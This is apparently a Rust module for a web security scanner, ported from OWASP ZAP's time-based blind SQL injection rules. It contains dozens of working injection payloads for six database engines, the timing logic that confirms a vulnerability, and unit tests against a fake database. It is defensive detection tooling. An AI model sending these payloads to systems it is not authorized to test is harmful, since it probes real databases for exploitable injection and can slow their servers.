//! Time-based (blind) SQL injection, one rule per RDBMS.
//!
//! Ported from OWASP ZAP's `SqlInjectionMySqlTimingScanRule` (40019),
//! `SqlInjectionHypersonicTimingScanRule` (40020),
//! `SqlInjectionOracleTimingScanRule` (40021),
//! `SqlInjectionPostgreSqlTimingScanRule` (40022),
//! `SqlInjectionSqLiteTimingScanRule` (40024) and
//! `SqlInjectionMsSqlTimingScanRule` (40027) (zap-extensions `ascanrules`,
//! Apache-2.0), by way of brainproxy's
//! `scan/active/rules/injection/sql_injection_*_timing.rs` (Apache-2.0).
//!
//! Each rule injects a payload that asks the database to pause and confirms,
//! over the engine's [`timing`](crate::timing) helper, that the slow request is
//! reliably slower than a control by about the requested delay. Because they
//! make the server wait, these rules are `intrusive` and off by default.

use std::time::Duration;

use oxytalon_model::{Confidence, Severity};

use super::super::common::{by_strength, point};
use crate::probe::{BoxFuture, Response};
use crate::rule::{ActiveRule, AlertDef, Category, Cx, RuleScope};
use crate::timing::{self, Timing};

const DESC: &str = "SQL injection may be possible.";
const SOLN: &str = "Do not trust client side input, even if there is client side validation in place.\n\
    In general, type check all data on the server side.\n\
    If the application uses JDBC, use PreparedStatement or CallableStatement, with parameters passed by '?'\n\
    If the application uses ASP, use ADO Command Objects with strong type checking and parameterized queries.\n\
    If database Stored Procedures can be used, use them.\n\
    Do *not* concatenate strings into queries in the stored procedure, or use 'exec', 'exec immediate', or \
    equivalent functionality!\n\
    Do not create dynamic SQL queries using simple string concatenation.\n\
    Escape all data received from the client.\n\
    Apply an 'allow list' of allowed characters, or a 'deny list' of disallowed characters in user input.\n\
    Apply the principle of least privilege by using the least privileged database user possible.";
const REFS: &[&str] =
    &["https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html"];

const VALUE: &str = "<<<<ORIGINALVALUE>>>>";
const SLEEP: &str = "<<<<SLEEP>>>>";

/// Assemble a template into a payload with the original value and sleep token.
fn assemble(template: &str, value: &str, sleep: &str) -> String {
    template.replace(VALUE, value).replace(SLEEP, sleep)
}

fn other_info(attack: &str, slow_ms: u128, value: &str, base_ms: u128) -> String {
    use super::super::common::grouped;
    format!(
        "The query time is controllable using parameter value [{attack}], which caused the request to take \
         [{}] milliseconds, when the original unmodified query with value [{value}] took [{}] milliseconds.",
        grouped(slow_ms as i64),
        grouped(base_ms as i64)
    )
}

/// How a RDBMS writes a requested delay of `secs` whole seconds.
type Token = fn(u64) -> String;

/// One time-based SQL injection rule.
struct Spec {
    id: &'static str,
    plugin: u32,
    alert: &'static AlertDef,
    templates: &'static [&'static str],
    /// Templates tried at LOW, MEDIUM, HIGH, INSANE.
    limits: [usize; 4],
    token: Token,
}

/// Confirm that one template's payload controls the response time: send a slow
/// payload and an instant control in alternating rounds and require the engine's
/// timing helper to attribute the delay to the payload.
async fn confirm(cx: &Cx<'_>, make: impl Fn(u64) -> String) -> Option<(String, Response, u128)> {
    const ROUNDS: usize = 2;
    for &secs in timing::delays(cx.strength()) {
        let delay = Duration::from_secs(secs);
        let mut rounds = Vec::new();
        let mut last_slow = None;
        let mut payload = String::new();
        for _ in 0..ROUNDS {
            if cx.stopped() {
                return None;
            }
            payload = make(secs);
            let slow = cx.send_payload_delayed(&payload, delay).await.ok()?;
            let control = cx.send_payload(&make(0)).await.ok()?;
            rounds.push((slow.duration, control.duration));
            last_slow = Some(slow);
        }
        if timing::attributable(delay, &rounds) == Timing::Confirmed {
            let slow = last_slow?;
            let ms = slow.duration.as_millis();
            return Some((payload, slow, ms));
        }
    }
    None
}

async fn scan(cx: &Cx<'_>, spec: &Spec) {
    let (param, value) = point(cx);
    let max = by_strength(cx.strength(), spec.limits);
    for template in spec.templates.iter().take(max) {
        if cx.stopped() {
            return;
        }
        if let Some((payload, resp, slow_ms)) =
            confirm(cx, |secs| assemble(template, &value, &(spec.token)(secs))).await
        {
            let info = other_info(
                &payload,
                slow_ms,
                &value,
                cx.base_response().duration.as_millis(),
            );
            let finding = spec
                .alert
                .raise(Some(param.clone()), "")
                .payload(payload)
                .other_info(info);
            cx.report(finding, &resp);
            return;
        }
    }
}

macro_rules! sql_timing_rule {
    ($rule:ident, $spec:ident, $alert:ident, $id:literal, $plugin:literal, $name:literal,
     $templates:ident, $limits:expr, $token:expr) => {
        static $alert: AlertDef = AlertDef {
            alert_ref: stringify!($plugin),
            name: $name,
            severity: Severity::High,
            confidence: Confidence::Medium,
            cwe: 89,
            wasc: 19,
            description: DESC,
            solution: SOLN,
            references: REFS,
        };
        static $spec: Spec = Spec {
            id: $id,
            plugin: $plugin,
            alert: &$alert,
            templates: &$templates,
            limits: $limits,
            token: $token,
        };
        pub struct $rule;
        impl ActiveRule for $rule {
            fn id(&self) -> &'static str {
                $spec.id
            }
            fn name(&self) -> &'static str {
                $name
            }
            fn zap_plugin_id(&self) -> u32 {
                $spec.plugin
            }
            fn cwe(&self) -> u32 {
                89
            }
            fn wasc(&self) -> u32 {
                19
            }
            fn category(&self) -> Category {
                Category::Injection
            }
            fn alerts(&self) -> &'static [&'static AlertDef] {
                static ALERTS: [&AlertDef; 1] = [&$alert];
                &ALERTS
            }
            fn scope(&self) -> RuleScope {
                RuleScope::Param
            }
            fn intrusive(&self) -> bool {
                true
            }
            fn scan<'a>(&'a self, cx: &'a Cx<'a>) -> BoxFuture<'a, ()> {
                Box::pin(scan(cx, &$spec))
            }
        }
    };
}

// MySQL >= 5.0.12 sleep(); ZAP SqlInjectionMySqlTimingScanRule.
const MYSQL: [&str; 21] = [
    "<<<<ORIGINALVALUE>>>> / sleep(<<<<SLEEP>>>>) ",
    "<<<<ORIGINALVALUE>>>>' / sleep(<<<<SLEEP>>>>) / '",
    "<<<<ORIGINALVALUE>>>>\" / sleep(<<<<SLEEP>>>>) / \"",
    "<<<<ORIGINALVALUE>>>> and 0 in (select sleep(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>' and 0 in (select sleep(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" and 0 in (select sleep(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>> where 0 in (select sleep(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>' where 0 in (select sleep(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" where 0 in (select sleep(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>> or 0 in (select sleep(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>' or 0 in (select sleep(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" or 0 in (select sleep(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>> where 0 in (select sleep(<<<<SLEEP>>>>) ) ",
    "<<<<ORIGINALVALUE>>>>' where 0 in (select sleep(<<<<SLEEP>>>>) ) and ''='",
    "<<<<ORIGINALVALUE>>>>\" where 0 in (select sleep(<<<<SLEEP>>>>) ) and \"\"=\"",
    "<<<<ORIGINALVALUE>>>> and 0 in (select sleep(<<<<SLEEP>>>>) ) ",
    "<<<<ORIGINALVALUE>>>>' and 0 in (select sleep(<<<<SLEEP>>>>) ) and ''='",
    "<<<<ORIGINALVALUE>>>>\" and 0 in (select sleep(<<<<SLEEP>>>>) ) and \"\"=\"",
    "<<<<ORIGINALVALUE>>>> or 0 in (select sleep(<<<<SLEEP>>>>) ) ",
    "<<<<ORIGINALVALUE>>>>' or 0 in (select sleep(<<<<SLEEP>>>>) ) and ''='",
    "<<<<ORIGINALVALUE>>>>\" or 0 in (select sleep(<<<<SLEEP>>>>) ) and \"\"=\"",
];
fn secs(x: u64) -> String {
    x.to_string()
}
sql_timing_rule!(
    SqlInjectionMySqlTiming,
    MYSQL_SPEC,
    MYSQL_ALERT,
    "active/sqli-mysql-timing",
    40019,
    "SQL Injection - MySQL (Time Based)",
    MYSQL,
    [6, 10, 12, 21],
    secs
);

// PostgreSQL pg_sleep(); ZAP SqlInjectionPostgreSqlTimingScanRule.
const POSTGRES: [&str; 15] = [
    "case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end -- ",
    "'case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end -- ",
    "\"case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end -- ",
    "<<<<ORIGINALVALUE>>>> / case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ",
    "<<<<ORIGINALVALUE>>>>' / case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end / '",
    "<<<<ORIGINALVALUE>>>>\" / case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end / \"",
    "<<<<ORIGINALVALUE>>>> where 0 in (select case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>' where 0 in (select case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>\" where 0 in (select case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>> and 0 in (select case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>' and 0 in (select case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>\" and 0 in (select case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>> or 0 in (select case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>' or 0 in (select case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>\" or 0 in (select case when cast(pg_sleep(<<<<SLEEP>>>>) as varchar) > '' then 0 else 1 end ) -- ",
];
sql_timing_rule!(
    SqlInjectionPostgreSqlTiming,
    POSTGRES_SPEC,
    POSTGRES_ALERT,
    "active/sqli-postgresql-timing",
    40022,
    "SQL Injection - PostgreSQL (Time Based)",
    POSTGRES,
    [3, 5, 10, 15],
    secs
);

// Oracle DBMS_SESSION.SLEEP(); ZAP SqlInjectionOracleTimingScanRule.
const ORACLE: [&str; 12] = [
    "(DBMS_SESSION.SLEEP(<<<<SLEEP>>>>))",
    "<<<<ORIGINALVALUE>>>> / (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) ",
    "<<<<ORIGINALVALUE>>>>' / (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) / '",
    "<<<<ORIGINALVALUE>>>>\" / (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) / \"",
    "<<<<ORIGINALVALUE>>>> and exists (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) -- ",
    "<<<<ORIGINALVALUE>>>>' and exists (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) -- ",
    "<<<<ORIGINALVALUE>>>>\" and exists (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) -- ",
    "<<<<ORIGINALVALUE>>>>) and exists (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) -- ",
    "<<<<ORIGINALVALUE>>>> or exists (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) -- ",
    "<<<<ORIGINALVALUE>>>>' or exists (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) -- ",
    "<<<<ORIGINALVALUE>>>>\" or exists (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) -- ",
    "<<<<ORIGINALVALUE>>>>) or exists (DBMS_SESSION.SLEEP(<<<<SLEEP>>>>)) -- ",
];
sql_timing_rule!(
    SqlInjectionOracleTiming,
    ORACLE_SPEC,
    ORACLE_ALERT,
    "active/sqli-oracle-timing",
    40021,
    "SQL Injection - Oracle (Time Based)",
    ORACLE,
    [3, 5, 10, 12],
    secs
);

// MSSQL WAITFOR DELAY 'hh:mm:ss'; ZAP SqlInjectionMsSqlTimingScanRule.
const MSSQL: [&str; 15] = [
    "<<<<ORIGINALVALUE>>>> WAITFOR DELAY '<<<<SLEEP>>>>' -- ",
    "<<<<ORIGINALVALUE>>>>' WAITFOR DELAY '<<<<SLEEP>>>>' -- ",
    "<<<<ORIGINALVALUE>>>>\" WAITFOR DELAY '<<<<SLEEP>>>>' -- ",
    "<<<<ORIGINALVALUE>>>>) WAITFOR DELAY '<<<<SLEEP>>>>' -- ",
    "<<<<ORIGINALVALUE>>>>) ' WAITFOR DELAY '<<<<SLEEP>>>>' -- ",
    "<<<<ORIGINALVALUE>>>>) \" WAITFOR DELAY '<<<<SLEEP>>>>' -- ",
    "<<<<ORIGINALVALUE>>>>)) WAITFOR DELAY '<<<<SLEEP>>>>' -- ",
    "<<<<ORIGINALVALUE>>>>)) ' WAITFOR DELAY '<<<<SLEEP>>>>' -- ",
    "<<<<ORIGINALVALUE>>>>)) \" WAITFOR DELAY '<<<<SLEEP>>>>' -- ",
    "<<<<ORIGINALVALUE>>>>) WAITFOR DELAY '<<<<SLEEP>>>>' (",
    "<<<<ORIGINALVALUE>>>>) ' WAITFOR DELAY '<<<<SLEEP>>>>' (",
    "<<<<ORIGINALVALUE>>>>) \" WAITFOR DELAY '<<<<SLEEP>>>>' (",
    "<<<<ORIGINALVALUE>>>>)) WAITFOR DELAY '<<<<SLEEP>>>>' ((",
    "<<<<ORIGINALVALUE>>>>)) ' WAITFOR DELAY '<<<<SLEEP>>>>' ((",
    "<<<<ORIGINALVALUE>>>>)) \" WAITFOR DELAY '<<<<SLEEP>>>>' ((",
];
fn hms(x: u64) -> String {
    format!("{}:{}:{}", x / 3600, (x % 3600) / 60, x % 60)
}
sql_timing_rule!(
    SqlInjectionMsSqlTiming,
    MSSQL_SPEC,
    MSSQL_ALERT,
    "active/sqli-mssql-timing",
    40027,
    "SQL Injection - MsSQL (Time Based)",
    MSSQL,
    [6, 10, 12, 15],
    hms
);

// Hypersonic (HSQLDB) java.lang.Thread.sleep(ms); ZAP SqlInjectionHypersonicTimingScanRule.
const HYPERSONIC: [&str; 15] = [
    "; select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ",
    "'; select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ",
    "\"; select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ",
    "); select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ",
    "<<<<ORIGINALVALUE>>>> / \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) ",
    "<<<<ORIGINALVALUE>>>>' / \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) / '",
    "<<<<ORIGINALVALUE>>>>\" / \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) / \"",
    "<<<<ORIGINALVALUE>>>> and exists ( select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>' and exists ( select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" and exists ( select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>) and exists ( select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>> or exists ( select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>' or exists ( select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" or exists ( select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) ) -- ",
    "<<<<ORIGINALVALUE>>>>) or exists ( select \"java.lang.Thread.sleep\"(<<<<SLEEP>>>>) ) -- ",
];
fn millis(x: u64) -> String {
    (x * 1000).to_string()
}
sql_timing_rule!(
    SqlInjectionHypersonicTiming,
    HYPERSONIC_SPEC,
    HYPERSONIC_ALERT,
    "active/sqli-hypersonic-timing",
    40020,
    "SQL Injection - Hypersonic SQL (Time Based)",
    HYPERSONIC,
    [6, 10, 12, 15],
    millis
);

// SQLite has no sleep(): a recursive CTE of N rows is the work. ZAP
// SqlInjectionSqLiteTimingScanRule. The <<<<SLEEP>>>> token is whole seconds,
// scaled here to a row count chosen to take at least that long.
const SQLITE_ROWS_PER_SEC: u64 = 2_000_000;
const SQLITE: [&str; 6] = [
    "case (with recursive bp(i) as (select 1 union all select i+1 from bp limit <<<<SLEEP>>>>) select count(*) from bp) when 0 then 1 else 1 end ",
    "<<<<ORIGINALVALUE>>>> * case (with recursive bp(i) as (select 1 union all select i+1 from bp limit <<<<SLEEP>>>>) select count(*) from bp) when 0 then 1 else 1 end ",
    "<<<<ORIGINALVALUE>>>>' | case (with recursive bp(i) as (select 1 union all select i+1 from bp limit <<<<SLEEP>>>>) select count(*) from bp) when 0 then \"\" else \"\" end | '",
    "<<<<ORIGINALVALUE>>>>\" | case (with recursive bp(i) as (select 1 union all select i+1 from bp limit <<<<SLEEP>>>>) select count(*) from bp) when 0 then \"\" else \"\" end | \"",
    "<<<<ORIGINALVALUE>>>>' | case (with recursive bp(i) as (select 1 union all select i+1 from bp limit <<<<SLEEP>>>>) select count(*) from bp) when 0 then \"\" else \"\" end --",
    "<<<<ORIGINALVALUE>>>>\" | case (with recursive bp(i) as (select 1 union all select i+1 from bp limit <<<<SLEEP>>>>) select count(*) from bp) when 0 then \"\" else \"\" end --",
];
fn rows(x: u64) -> String {
    (x * SQLITE_ROWS_PER_SEC).to_string()
}
sql_timing_rule!(
    SqlInjectionSqLiteTiming,
    SQLITE_SPEC,
    SQLITE_ALERT,
    "active/sqli-sqlite-timing",
    40024,
    "SQL Injection - SQLite (Time Based)",
    SQLITE,
    [1, 3, 6, 6],
    rows
);

#[cfg(test)]
mod tests {
    use super::*;
    use crate::points::{PointKind, PointOptions, points};
    use crate::policy::{Strength, Threshold};
    use crate::probe::FakeProbe;
    use crate::raw::target;

    fn resp(secs: u64) -> Response {
        let mut r = Response::new(
            200,
            vec![("Content-Type".into(), "text/html".into())],
            b"ok".to_vec(),
        );
        r.duration = Duration::from_millis(secs * 1000 + 50);
        r
    }

    /// A fake vulnerable DB: the query value is injected into a SQL statement;
    /// `detect` pulls the requested pause (whole seconds) out of the payload.
    async fn scan_rule(
        rule: &dyn ActiveRule,
        detect: impl Fn(&str) -> u64 + Send + Sync + 'static,
    ) -> (usize, usize) {
        let raw = b"GET /s?id=7 HTTP/1.1\r\nHost: h\r\n\r\n".to_vec();
        let pts = points(&raw, &PointOptions::default());
        let point = pts
            .into_iter()
            .find(|p| p.kind == PointKind::Query)
            .unwrap();
        let probe = FakeProbe::new(move |raw| {
            let t = target(raw);
            let v = t.split("id=").nth(1).unwrap_or("");
            let decoded = crate::encode::url_decode(v);
            Ok(resp(detect(&decoded)))
        });
        let base = {
            let mut r = Response::new(
                200,
                vec![("Content-Type".into(), "text/html".into())],
                b"ok".to_vec(),
            );
            r.duration = Duration::from_millis(40);
            r
        };
        let cx = Cx::new(
            &probe,
            raw,
            base,
            Some(point),
            Strength::Low,
            Threshold::Low,
        );
        rule.scan(&cx).await;
        (cx.take_findings().len(), probe.count())
    }

    #[tokio::test]
    async fn mysql_sleep_is_found() {
        // Vulnerable: sleep(N) actually pauses N seconds.
        let (n, _) = scan_rule(&SqlInjectionMySqlTiming, |p| {
            p.find("sleep(")
                .and_then(|i| p[i + 6..].split(')').next())
                .and_then(|s| s.trim().parse::<u64>().ok())
                .unwrap_or(0)
        })
        .await;
        assert_eq!(n, 1);
    }

    #[tokio::test]
    async fn mysql_safe_is_quiet() {
        let (n, _) = scan_rule(&SqlInjectionMySqlTiming, |_| 0).await;
        assert_eq!(n, 0);
    }

    #[tokio::test]
    async fn mssql_waitfor_is_found() {
        let (n, _) = scan_rule(&SqlInjectionMsSqlTiming, |p| {
            // WAITFOR DELAY 'h:m:s'
            p.split("WAITFOR DELAY '")
                .nth(1)
                .and_then(|s| s.split('\'').next())
                .and_then(|hms| {
                    let parts: Vec<u64> = hms.split(':').filter_map(|x| x.parse().ok()).collect();
                    (parts.len() == 3).then(|| parts[0] * 3600 + parts[1] * 60 + parts[2])
                })
                .unwrap_or(0)
        })
        .await;
        assert_eq!(n, 1);
    }

    #[tokio::test]
    async fn sqlite_rows_is_found() {
        let (n, _) = scan_rule(&SqlInjectionSqLiteTiming, |p| {
            p.split("limit ")
                .nth(1)
                .and_then(|s| s.split(')').next())
                .and_then(|s| s.trim().parse::<u64>().ok())
                .map(|rows| rows / SQLITE_ROWS_PER_SEC)
                .unwrap_or(0)
        })
        .await;
        assert_eq!(n, 1);
    }

    #[tokio::test]
    async fn all_variants_quiet_on_safe_app() {
        for rule in [
            &SqlInjectionMySqlTiming as &dyn ActiveRule,
            &SqlInjectionPostgreSqlTiming,
            &SqlInjectionOracleTiming,
            &SqlInjectionMsSqlTiming,
            &SqlInjectionHypersonicTiming,
            &SqlInjectionSqLiteTiming,
        ] {
            let (n, _) = scan_rule(rule, |_| 0).await;
            assert_eq!(n, 0, "{}", rule.id());
        }
    }

    #[test]
    fn assembles_payloads() {
        assert_eq!(assemble(MYSQL[1], "test", "5"), "test' / sleep(5) / '");
        assert_eq!(hms(5), "0:0:5");
        assert_eq!(hms(3661), "1:1:1");
    }
}
